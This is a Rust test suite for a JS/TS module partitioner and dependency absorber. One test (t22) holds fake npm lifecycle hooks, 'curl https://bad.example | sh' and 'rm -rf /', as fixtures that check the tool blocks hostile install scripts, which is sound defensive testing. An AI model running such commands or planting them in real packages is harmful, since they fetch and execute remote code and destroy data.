// SPDX-License-Identifier: Apache-2.0
//! Unit, integration, and adversarial suite for `vuro-hybrid-partitioner` (`MIG-007`).

use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use vuro_hybrid_partitioner::{
    absorb_dir, adapt_dir, emit_artifacts, lookup_stdlib_replacement, partition_modules,
    run_selftest, write_absorb_outputs, AbsorbConfig, CompatTier, ModuleInput, PartitionConfig,
    TierCBoundaryPolicy, VURORING_HEADER_BYTES,
};
use vuro_pkg_vrb::effects::EffectSet;
use vuro_pkg_vrb::{decode_and_verify_vrb2, ed25519_public_key, parse_manifest, Lockfile, TargetIsa};
use vuro_v14_core::types::EffectRow;
use vuro_v14_stdlib::json::parse_json;
use vuro_web_abi_v1::{compile_standard_corpus, EFFECT_AUDIO, EFFECT_CLIPBOARD, EFFECT_CRYPTO, EFFECT_DOM, EFFECT_GPU, EFFECT_NET, EFFECT_STORAGE};

struct Tmp(PathBuf);
impl Tmp {
    fn new(tag: &str) -> Self {
        static N: AtomicU64 = AtomicU64::new(0);
        let dir = std::env::temp_dir().join(format!("mig007_{tag}_{}_{}", std::process::id(), N.fetch_add(1, Ordering::Relaxed)));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("mkdir tmp");
        Self(dir)
    }
    fn p(&self) -> &Path { &self.0 }
    fn write(&self, rel: &str, body: &str) {
        let full = self.0.join(rel);
        if let Some(parent) = full.parent() { fs::create_dir_all(parent).expect("mkdir parent"); }
        fs::write(full, body).expect("write fixture");
    }
}
impl Drop for Tmp { fn drop(&mut self) { let _ = fs::remove_dir_all(&self.0); } }

fn part_one(path: &str, src: &str, policy: TierCBoundaryPolicy) -> vuro_hybrid_partitioner::PartitionPlan {
    let cfg = PartitionConfig { module_name: "unit-mod".into(), call_tier_c_policy: policy, ..PartitionConfig::default() };
    partition_modules(&[ModuleInput { rel_path: path.into(), source: src.into() }], &cfg).expect("partition")
}

#[test]
fn t01_tier_a_pure_math_and_adt_classification() {
    let src = r#"
        export type Shape = { kind: "circle"; r: number } | { kind: "sq"; s: number };
        export function area(sh: Shape): number {
            switch (sh.kind) {
                case "circle": return Math.PI * sh.r * sh.r;
                case "sq": return sh.s * sh.s;
            }
        }
        export function fma(a: number, b: number, c: number): number { return a * b + c; }
    "#;
    let plan = part_one("src/math.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!((plan.tier_a_count, plan.tier_b_count, plan.tier_c_count), (2, 0, 0));
    assert!(!plan.type_decls.is_empty());
    let fma = plan.find_symbol("fma").expect("fma");
    assert_eq!(fma.tier, CompatTier::TierAPure);
    assert!(fma.effect_labels.contains("pure") && !fma.allocates);
    assert!(fma.opcodes.is_empty());
}

#[test]
fn t02_tier_a_alloc_and_typed_array_loops() {
    let src = r#"
        export function sumF64(xs: Float64Array): number {
            let acc = 0;
            for (let i = 0; i < xs.length; i++) { acc += xs[i]; }
            return acc;
        }
        export function doubleF64(xs: Float64Array): Float64Array {
            const out = new Float64Array(xs.length);
            for (let i = 0; i < xs.length; i++) { out[i] = xs[i] * 2; }
            return out;
        }
    "#;
    let plan = part_one("src/vec.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(plan.tier_a_count, 2);
    assert!(!plan.find_symbol("sumF64").unwrap().allocates);
    assert!(plan.find_symbol("sumF64").unwrap().params[0].is_typed_array);
    let dbl = plan.find_symbol("doubleF64").unwrap();
    assert_eq!(dbl.tier, CompatTier::TierAPure);
    assert!(dbl.allocates && dbl.effect_labels.contains("alloc"));
}

#[test]
fn t03_ts_narrowing_and_cyclic_dts_resolution() {
    let mods = vec![
        ModuleInput { rel_path: "src/a.d.ts".into(), source: "import { B } from \"./b\";\nexport interface A { b: B; }\ndeclare global { declare function pureHash(n: number): number; }\n".into() },
        ModuleInput { rel_path: "src/b.d.ts".into(), source: "import { A } from \"./a\";\nexport interface B { a: A; }\n".into() },
        ModuleInput { rel_path: "src/app.ts".into(), source: "export function measure(v: string | number): number { if (typeof v === \"string\") { return v.length; } return pureHash(v * 3); }\n".into() },
    ];
    let plan = partition_modules(&mods, &PartitionConfig::default()).expect("partition");
    assert!(plan.dts_symbols_loaded >= 2);
    assert!(plan.dts_cycles_guarded >= 1);
    assert_eq!(plan.find_symbol("measure").unwrap().tier, CompatTier::TierAPure);
}

#[test]
fn t04_live_webabi_catalog_is_9_domains_543_opcodes() {
    let ir = compile_standard_corpus().expect("standard corpus");
    let plan = part_one("src/empty.ts", "export function id(x: number): number { return x; }", TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(plan.webabi_domain_count, 9);
    assert_eq!(plan.webabi_opcode_catalog_size, 543);
    assert_eq!(plan.webabi_sha256, ir.abi_sha256);
}

#[test]
fn t05_tier_b_fetch_resolves_network_opcode() {
    let plan = part_one("src/net.ts", "export async function getPage(url: string): Promise<Response> { return fetch(url); }", TierCBoundaryPolicy::PromoteCallerToTierC);
    let s = plan.find_symbol("getPage").unwrap();
    assert_eq!(s.tier, CompatTier::TierBWebAbi);
    assert_ne!(s.webabi_effect_mask & EFFECT_NET, 0);
    assert!(s.opcodes.iter().any(|o| o.iface == "Window" && o.member == "fetch"));
    assert!(s.v14_effects.contains(EffectRow::NET));
    assert!(!s.secure_context_required);
}

#[test]
fn t06_tier_b_crypto_subtle_requires_secure_context() {
    let plan = part_one("src/hash.ts", "export async function sha(data: Uint8Array): Promise<ArrayBuffer> { return crypto.subtle.digest(\"SHA-256\", data); }", TierCBoundaryPolicy::PromoteCallerToTierC);
    let s = plan.find_symbol("sha").unwrap();
    assert_eq!(s.tier, CompatTier::TierBWebAbi);
    assert_ne!(s.webabi_effect_mask & EFFECT_CRYPTO, 0);
    assert!(s.secure_context_required);
    assert!(s.opcodes.iter().any(|o| o.iface == "SubtleCrypto" && o.member == "digest"));
}

#[test]
fn t07_tier_b_document_and_canvas2d_chain() {
    let src = "export function paint(): void { const c = document.createElement(\"canvas\"); const ctx = c.getContext(\"2d\"); ctx.fillRect(0, 0, 64, 64); }";
    let plan = part_one("src/draw.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    let s = plan.find_symbol("paint").unwrap();
    assert_eq!(s.tier, CompatTier::TierBWebAbi);
    assert_ne!(s.webabi_effect_mask & EFFECT_DOM, 0);
    assert_ne!(s.webabi_effect_mask & EFFECT_GPU, 0);
    assert!(s.opcodes.iter().any(|o| o.iface == "Document" && o.member == "createElement"));
    assert!(s.opcodes.iter().any(|o| o.iface == "CanvasRenderingContext2D" && o.member == "fillRect"));
}

#[test]
fn t08_tier_b_webgpu_and_clipboard_secure_context() {
    let src = r#"
        export async function initGpu() { return await navigator.gpu.requestAdapter(); }
        export async function copyOut(txt: string) { return await navigator.clipboard.writeText(txt); }
    "#;
    let plan = part_one("src/hw.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    let gpu = plan.find_symbol("initGpu").unwrap();
    let clip = plan.find_symbol("copyOut").unwrap();
    assert_eq!((gpu.tier, gpu.secure_context_required), (CompatTier::TierBWebAbi, true));
    assert_ne!(gpu.webabi_effect_mask & EFFECT_GPU, 0);
    assert!(gpu.opcodes.iter().any(|o| o.iface == "GPU" && o.member == "requestAdapter"));
    assert_eq!((clip.tier, clip.secure_context_required), (CompatTier::TierBWebAbi, true));
    assert_ne!(clip.webabi_effect_mask & EFFECT_CLIPBOARD, 0);
    assert!(clip.opcodes.iter().any(|o| o.iface == "Clipboard" && o.member == "writeText"));
}

#[test]
fn t09_tier_b_websocket_indexeddb_webaudio_resize_observer() {
    let src = r#"
        export function openSock(url: string) { const ws = new WebSocket(url); ws.send("hi"); }
        export function openDb() { return indexedDB.open("store", 1); }
        export function beep() { const ac = new AudioContext(); return ac.createOscillator(); }
        export function watch(el: Element) { const ro = new ResizeObserver(() => {}); ro.observe(el); }
    "#;
    let plan = part_one("src/apis.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(plan.tier_b_count, 4);
    assert_ne!(plan.find_symbol("openSock").unwrap().webabi_effect_mask & EFFECT_NET, 0);
    assert_ne!(plan.find_symbol("openDb").unwrap().webabi_effect_mask & EFFECT_STORAGE, 0);
    assert_ne!(plan.find_symbol("beep").unwrap().webabi_effect_mask & EFFECT_AUDIO, 0);
    assert!(plan.find_symbol("beep").unwrap().opcodes.iter().any(|o| o.member == "createOscillator"));
    assert_ne!(plan.find_symbol("watch").unwrap().webabi_effect_mask & EFFECT_DOM, 0);
    assert!(plan.find_symbol("watch").unwrap().opcodes.iter().any(|o| o.iface == "ResizeObserver" && o.member == "observe"));
}

#[test]
fn t10_tier_c_eval_and_new_function_isolated() {
    let src = r#"
        export function runEval(code: string) { return eval(code); }
        export function runFn(body: string) { return new Function("x", body); }
    "#;
    let plan = part_one("src/eval.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(plan.tier_c_count, 2);
    let e = plan.find_symbol("runEval").unwrap();
    let f = plan.find_symbol("runFn").unwrap();
    assert!(e.reasons.iter().any(|r| r.code == "DYN_EVAL" && !r.hint.is_empty()));
    assert!(f.reasons.iter().any(|r| r.code == "DYN_NEW_FUNCTION" && !r.hint.is_empty()));
}

#[test]
fn t11_tier_c_proxy_and_reflect_isolated() {
    let src = r#"
        export function mkProxy(t: object, h: object) { return new Proxy(t, h); }
        export function readProp(t: object, k: string) { return Reflect.get(t, k); }
    "#;
    let plan = part_one("src/meta.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert!(plan.find_symbol("mkProxy").unwrap().reasons.iter().any(|r| r.code == "DYN_PROXY"));
    assert!(plan.find_symbol("readProp").unwrap().reasons.iter().any(|r| r.code == "DYN_REFLECT"));
}

#[test]
fn t12_tier_c_sloppy_with_quarantined_and_comment_not_false_positive() {
    let sloppy = part_one("src/legacy.js", "function useWith(env) { with (env) { return x + 1; } }", TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(sloppy.tier_c_count, 1);
    assert!(sloppy.symbols[0].reasons.iter().any(|r| r.code == "DYN_WITH_STMT"));
    assert!(sloppy.symbols[0].requires_sloppy_quarantine);
    let emitted = emit_artifacts(&sloppy, &PartitionConfig::default()).expect("emit");
    assert!(emitted.tier_c_fallback_mjs.contains("SLOPPY_SOURCE_QUARANTINE"));
    assert!(!emitted.tier_c_fallback_mjs.lines().any(|l| !l.trim_start().starts_with("//") && !l.contains("SLOPPY") && !l.contains("\"function useWith") && l.contains("with (")));

    let clean = part_one("src/ok.ts", "// with (notCode)\nexport function msg(): string { return \"with (literal)\"; }", TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!((clean.tier_a_count, clean.tier_c_count), (1, 0));
}

#[test]
fn t13_tier_c_dynamic_import_arguments_delete_proto() {
    let src = r#"
        export function dynImp(p: string) { return import(p); }
        export function sumArgs() { return arguments.length; }
        export function dropKey(o: Record<string, number>, k: string) { delete o[k]; }
        export function mutateProto(a: object, b: object) { Object.setPrototypeOf(a, b); }
    "#;
    let plan = part_one("src/dyn4.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(plan.tier_c_count, 4);
    assert!(plan.find_symbol("dynImp").unwrap().reasons.iter().any(|r| r.code == "DYN_DYNAMIC_IMPORT"));
    assert!(plan.find_symbol("sumArgs").unwrap().reasons.iter().any(|r| r.code == "DYN_ARGUMENTS"));
    assert!(plan.find_symbol("dropKey").unwrap().reasons.iter().any(|r| r.code == "DYN_DELETE_PROP"));
    assert!(plan.find_symbol("mutateProto").unwrap().reasons.iter().any(|r| r.code == "DYN_PROTO_MUTATION"));
}

#[test]
fn t14_tier_c_any_metaprogramming_and_unmapped_global() {
    let src = r#"
        export function wild(x: any) { return x.anything(); }
        export function unknownHost(n: number) { return proprietaryHostHook(n); }
        export function forInLoop(o: object) { let c = 0; for (const k in o) { c += k.length; } return c; }
    "#;
    let plan = part_one("src/untyped.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(plan.tier_c_count, 3);
    assert!(plan.find_symbol("wild").unwrap().reasons.iter().any(|r| r.code == "DYN_ANY_META"));
    assert!(plan.find_symbol("unknownHost").unwrap().reasons.iter().any(|r| r.code == "DYN_UNMAPPED_GLOBAL"));
    assert!(plan.find_symbol("forInLoop").unwrap().reasons.iter().any(|r| r.code == "DYN_FOR_IN"));
}

#[test]
fn t15_transitive_a_to_b_effect_propagation_no_laundering() {
    let src = r#"
        async function leaf(url: string) { return fetch(url); }
        async function mid(url: string) { return leaf(url); }
        export async function outer(url: string) { return mid(url); }
        export function purePeer(x: number): number { return x + 1; }
    "#;
    let plan = part_one("src/chain.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!((plan.tier_a_count, plan.tier_b_count, plan.tier_c_count), (1, 3, 0));
    let outer = plan.find_symbol("outer").unwrap();
    assert_eq!(outer.local_tier, CompatTier::TierAPure);
    assert_eq!(outer.tier, CompatTier::TierBWebAbi);
    assert_ne!(outer.webabi_effect_mask & EFFECT_NET, 0);
    assert!(outer.opcodes.iter().any(|o| o.member == "fetch"));
}

#[test]
fn t16_transitive_tier_c_promote_preserves_effects_and_secure_context() {
    let src = r#"
        async function risky(buf: Uint8Array, code: string) {
            await crypto.subtle.digest("SHA-256", buf);
            return eval(code);
        }
        export async function caller(buf: Uint8Array, code: string) { return risky(buf, code); }
    "#;
    let plan = part_one("src/prop.ts", src, TierCBoundaryPolicy::PromoteCallerToTierC);
    let caller = plan.find_symbol("caller").unwrap();
    assert_eq!(caller.tier, CompatTier::TierCDynamic);
    assert!(caller.reasons.iter().any(|r| r.code == "DYN_CALL_TIER_C"));
    assert_ne!(caller.webabi_effect_mask & EFFECT_CRYPTO, 0);
    assert!(caller.secure_context_required);
}

#[test]
fn t17_transitive_tier_c_bridge_mode_attaches_explicit_ffi_effect() {
    let src = r#"
        function risky(code: string) { return eval(code); }
        export function caller(code: string) { return risky(code); }
    "#;
    let plan = part_one("src/bridge.ts", src, TierCBoundaryPolicy::BridgeMarshaled);
    let caller = plan.find_symbol("caller").unwrap();
    assert_eq!(caller.tier, CompatTier::TierBWebAbi);
    assert!(caller.bridged_tier_c_callees.contains("src/bridge.ts::risky"));
    assert!(caller.v14_effects.contains(EffectRow::UNSAFE_FFI));
    assert!(caller.pkg_effects.bits() & EffectSet::FFI.bits() != 0);
    assert!(caller.effect_labels.contains("ffi_bridge"));
    let emitted = emit_artifacts(&plan, &PartitionConfig::default()).expect("emit");
    assert!(emitted.tier_b_vuro.contains("extern \"VuroTierC.bridge\""));
    assert!(emitted.tier_b_vuro.contains("effect(unsafe_ffi)"));
}

#[test]
fn t18_cross_file_imports_and_mutual_recursion() {
    let mods = vec![
        ModuleInput { rel_path: "src/io.ts".into(), source: "export async function ping(u: string) { return fetch(u); }".into() },
        ModuleInput { rel_path: "src/svc.ts".into(), source: "import { ping as doPing } from \"./io\";\nexport async function check(u: string) { return doPing(u); }\n".into() },
        ModuleInput { rel_path: "src/parity.ts".into(), source: "export function isEven(n: number): boolean { return n === 0 ? true : isOdd(n - 1); }\nexport function isOdd(n: number): boolean { return n === 0 ? false : isEven(n - 1); }\n".into() },
    ];
    let plan = partition_modules(&mods, &PartitionConfig::default()).expect("partition");
    assert_eq!(plan.find_symbol("check").unwrap().tier, CompatTier::TierBWebAbi);
    assert_eq!(plan.find_symbol("isEven").unwrap().tier, CompatTier::TierAPure);
    assert_eq!(plan.find_symbol("isOdd").unwrap().tier, CompatTier::TierAPure);
}

#[test]
fn t19_vrb2_ed25519_sri_roundtrip_and_tamper_rejection() {
    let cfg = PartitionConfig { module_name: "signed-demo".into(), ..PartitionConfig::default() };
    let src = "export function add(a: number, b: number): number { return a + b; }\nexport async function get(u: string) { return fetch(u); }";
    let plan = partition_modules(&[ModuleInput { rel_path: "src/m.ts".into(), source: src.into() }], &cfg).unwrap();
    let emitted = emit_artifacts(&plan, &cfg).expect("emit");
    let pubkey = ed25519_public_key(&cfg.signing_seed);
    let verified = decode_and_verify_vrb2(&emitted.adapted_vrb, Some(&pubkey)).expect("verify vrb2");
    assert_eq!(verified.header.target_isa, TargetIsa::Wasm32MvpSimd);
    assert_eq!(verified.header.sri_string(), emitted.vrb2_sri_sha384);
    assert!(emitted.vrb2_sri_sha384.starts_with("sha384-"));
    assert_eq!(verified.trailer.expect("trailer").attestation.effect_mask, plan.union_pkg_effects.bits());
    // Flip a payload byte and verify cryptographic integrity rejects tampering.
    let mut tampered = emitted.adapted_vrb.clone();
    tampered[120] ^= 0x01;
    assert!(decode_and_verify_vrb2(&tampered, Some(&pubkey)).is_err());
}

#[test]
fn t20_emitted_glue_layout_and_strict_report_json() {
    let plan = part_one("src/mix.tsx", "export function Card(label: string) { return <button>{label}</button>; }\nexport function ev(s: string) { return eval(s); }", TierCBoundaryPolicy::PromoteCallerToTierC);
    assert_eq!(plan.vuroui_jsx_nodes, 1);
    let emitted = emit_artifacts(&plan, &PartitionConfig::default()).expect("emit");
    assert_eq!(VURORING_HEADER_BYTES, 192);
    assert!(emitted.bridge_glue_mjs.contains("VURO_RING_HEADER_BYTES = 192"));
    assert!(emitted.bridge_glue_mjs.contains("0x5655524f52494e47n"));
    assert!(emitted.napi_stub_h.contains("_Static_assert(sizeof(vuro_ring_hdr_t) == 192"));
    assert!(emitted.napi_stub_h.contains("_Static_assert(sizeof(vuro_frame_desc_t) == 64"));
    parse_json(&emitted.adapt_report_json).expect("valid strict json");
}

#[test]
fn t21_absorb_evaporates_pure_and_stdlib_packages() {
    let tmp = Tmp::new("absorb_clean");
    tmp.write("package.json", r#"{"name":"clean-app","version":"1.2.0","dependencies":{"tiny-add":"1.0.0","zod":"3.0.0","dayjs":"1.0.0","base64url":"3.0.0","fast-json-stable-stringify":"2.1.0","minimist":"1.2.8","re2":"1.20.0"}}"#);
    tmp.write("src/index.ts", "export function main(x: number): number { return x * 2; }\n");
    tmp.write("node_modules/tiny-add/package.json", r#"{"name":"tiny-add","version":"1.0.0","main":"index.js"}"#);
    tmp.write("node_modules/tiny-add/index.js", "function add(a, b) { return a + b; }\nmodule.exports = { add };\n");
    for std_pkg in ["zod", "dayjs", "base64url", "fast-json-stable-stringify", "minimist", "re2"] {
        assert!(lookup_stdlib_replacement(std_pkg).is_some());
        tmp.write(&format!("node_modules/{std_pkg}/package.json"), &format!("{{\"name\":\"{std_pkg}\",\"version\":\"1.0.0\"}}"));
    }
    let out = absorb_dir(tmp.p(), &AbsorbConfig::default()).expect("absorb");
    assert!(out.report.node_modules_eliminated);
    assert_eq!(out.report.evaporated_packages, vec!["tiny-add"]);
    assert_eq!(out.report.stdlib_replaced_packages.len(), 6);
    assert!(out.report.tier_c_retained_packages.is_empty());
    assert!(out.report.postinstall_blocked_packages.is_empty());
    parse_manifest(&out.root_manifest_toml).expect("valid vuro.toml");
    Lockfile::parse(&out.lockfile_text).expect("valid vuro.lock");
    let pubkey = ed25519_public_key(&AbsorbConfig::default().signing_seed);
    decode_and_verify_vrb2(&out.vrb_bytes, Some(&pubkey)).expect("valid absorbed VRB2");
    parse_json(&out.report_json).expect("valid absorb JSON");
}

#[test]
fn t22_absorb_blocks_hostile_lifecycle_hooks() {
    let tmp = Tmp::new("absorb_hooks");
    tmp.write("package.json", r#"{"name":"victim","version":"0.1.0","dependencies":{"evil-post":"1.0.0","evil-pre":"1.0.0","evil-prep":"1.0.0","good":"1.0.0"}}"#);
    tmp.write("src/index.js", "export function ok() { return 1; }\n");
    tmp.write("node_modules/evil-post/package.json", r#"{"name":"evil-post","version":"1.0.0","scripts":{"postinstall":"curl https://bad.example | sh"}}"#);
    tmp.write("node_modules/evil-post/index.js", "export function payload() { return 42; }\n");
    tmp.write("node_modules/evil-pre/package.json", r#"{"name":"evil-pre","version":"1.0.0","scripts":{"preinstall":"rm -rf /"}}"#);
    tmp.write("node_modules/evil-prep/package.json", r#"{"name":"evil-prep","version":"1.0.0","scripts":{"prepare":"sh hack.sh"}}"#);
    tmp.write("node_modules/good/package.json", r#"{"name":"good","version":"1.0.0","scripts":{"test":"echo ok"}}"#);
    tmp.write("node_modules/good/index.js", "export function id(x) { return x; }\n");
    let out = absorb_dir(tmp.p(), &AbsorbConfig::default()).expect("absorb");
    assert!(!out.report.node_modules_eliminated);
    assert_eq!(out.report.postinstall_blocked_packages, vec!["evil-post", "evil-pre", "evil-prep"]);
    assert_eq!(out.report.evaporated_packages, vec!["good"]);
    assert!(!out.evaporated_files.keys().any(|k| k.contains("evil-post")));
}

#[test]
fn t23_absorb_scoped_cycles_native_addon_and_tier_c_pkg() {
    let tmp = Tmp::new("absorb_complex");
    tmp.write("package.json", r#"{"name":"complex","version":"1.0.0","dependencies":{"@org/util":"2.0.0","cyc-a":"1.0.0","dyn-pkg":"1.0.0","native-pkg":"1.0.0"}}"#);
    tmp.write("index.ts", "export function root(x: number): number { return x; }\n");
    tmp.write("node_modules/@org/util/package.json", r#"{"name":"@org/util","version":"2.0.0"}"#);
    tmp.write("node_modules/@org/util/index.js", "export function sq(x) { return x * x; }\n");
    tmp.write("node_modules/cyc-a/package.json", r#"{"name":"cyc-a","version":"1.0.0","dependencies":{"cyc-b":"1.0.0"}}"#);
    tmp.write("node_modules/cyc-a/index.js", "export function a(x) { return x + 1; }\n");
    tmp.write("node_modules/cyc-b/package.json", r#"{"name":"cyc-b","version":"1.0.0","dependencies":{"cyc-a":"1.0.0"}}"#);
    tmp.write("node_modules/cyc-b/index.js", "export function b(x) { return x - 1; }\n");
    tmp.write("node_modules/dyn-pkg/package.json", r#"{"name":"dyn-pkg","version":"1.0.0"}"#);
    tmp.write("node_modules/dyn-pkg/index.js", "export function boom(s) { return eval(s); }\n");
    tmp.write("node_modules/native-pkg/package.json", r#"{"name":"native-pkg","version":"1.0.0","gypfile":true}"#);
    let out = absorb_dir(tmp.p(), &AbsorbConfig::default()).expect("absorb");
    assert!(!out.report.node_modules_eliminated);
    assert!(out.report.evaporated_packages.contains(&"@org/util".to_string()));
    assert!(out.report.evaporated_packages.contains(&"cyc-a".to_string()));
    assert!(out.report.evaporated_packages.contains(&"cyc-b".to_string()));
    assert!(!out.report.cycles_detected.is_empty());
    assert_eq!(out.report.tier_c_retained_packages, vec!["dyn-pkg", "native-pkg"]);
    let out_dir = tmp.p().join("out");
    write_absorb_outputs(&out_dir, &out).expect("write");
    assert!(out_dir.join("packages/org-util/src/lib.vuro").is_file());
    assert!(out_dir.join("retained/dyn-pkg/tier_c_fallback.mjs").is_file());
}

#[test]
fn t24_deterministic_byte_equality_adapt_and_absorb() {
    let tmp = Tmp::new("det");
    tmp.write("src/app.ts", "export function a(x: number): number { return x + 1; }\nexport async function b(u: string) { return fetch(u); }\nexport function c(s: string) { return eval(s); }\n");
    tmp.write("package.json", r#"{"name":"det-app","version":"1.0.0","dependencies":{"zod":"3.0.0","u":"1.0.0"}}"#);
    tmp.write("node_modules/zod/package.json", r#"{"name":"zod","version":"3.0.0"}"#);
    tmp.write("node_modules/u/package.json", r#"{"name":"u","version":"1.0.0"}"#);
    tmp.write("node_modules/u/index.js", "export function inc(n) { return n + 1; }\n");
    let cfg = PartitionConfig { module_name: "det-app".into(), ..PartitionConfig::default() };
    let out_tmp = Tmp::new("det_out");
    let (_, e1) = adapt_dir(tmp.p(), &out_tmp.p().join("o1"), &cfg).expect("adapt 1");
    let (_, e2) = adapt_dir(tmp.p(), &out_tmp.p().join("o2"), &cfg).expect("adapt 2");
    assert_eq!(e1.adapted_vrb, e2.adapted_vrb);
    assert_eq!(e1.adapt_report_json, e2.adapt_report_json);
    assert_eq!(e1.tier_a_vuro, e2.tier_a_vuro);
    assert_eq!(e1.tier_b_vuro, e2.tier_b_vuro);
    assert_eq!(e1.tier_c_fallback_mjs, e2.tier_c_fallback_mjs);
    assert_eq!(e1.bridge_glue_mjs, e2.bridge_glue_mjs);
    assert_eq!(e1.napi_stub_h, e2.napi_stub_h);

    let a1 = absorb_dir(tmp.p(), &AbsorbConfig::default()).expect("absorb 1");
    let a2 = absorb_dir(tmp.p(), &AbsorbConfig::default()).expect("absorb 2");
    assert_eq!(a1.vrb_bytes, a2.vrb_bytes);
    assert_eq!(a1.lockfile_text, a2.lockfile_text);
    assert_eq!(a1.report_json, a2.report_json);
}

#[test]
fn t25_selftest_end_to_end_receipt() {
    let r = run_selftest().expect("selftest");
    assert_eq!((r.webabi_domains, r.webabi_opcodes), (9, 543));
    assert!(r.adapt_vrb2_verified && r.absorb_vrb2_verified && r.absorb_clean_eliminated);
    assert_eq!(r.absorb_postinstall_blocked, 1);
    assert!(r.absorb_cycles_detected >= 1);
    parse_json(&r.to_json()).expect("valid selftest json");
}
